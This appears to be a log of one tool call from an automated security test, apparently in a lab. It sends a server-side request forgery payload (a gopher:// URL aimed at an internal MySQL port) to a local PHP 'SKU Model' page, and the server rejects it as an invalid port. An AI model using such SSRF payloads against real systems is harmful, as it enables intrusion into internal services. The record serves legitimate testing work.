# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-1
- **Call ID**: 3EP4Kq4o7W7bDxbvExW8qKq7srh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=gopher://127.0.0.1:3306/_
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (289 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 39
Content-Type: application/x-www-form-urlencoded

url=gopher%3A%2F%2F127.0.0.1%3A3306%2F_
[info] remote 127.0.0.1:8081 is open
[info] dns: 185ns, connect: 239.466µs, server: 12.742778ms, total: 13.406278ms
[info] response: HTTP/1.1 200 OK (body size: 615)
[info] request packet [size:289] saved to /home/djx/yakit-projects/temp/http-request-3134682347.txt
[info] response packet [size:813] saved to /home/djx/yakit-projects/temp/http-response-2477928564.txt
[info] response packet (813 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 15:00:09 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 615

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="gopher://127.0.0.1:3306/_" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid port. Only connections to port 4455 are allowed.
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
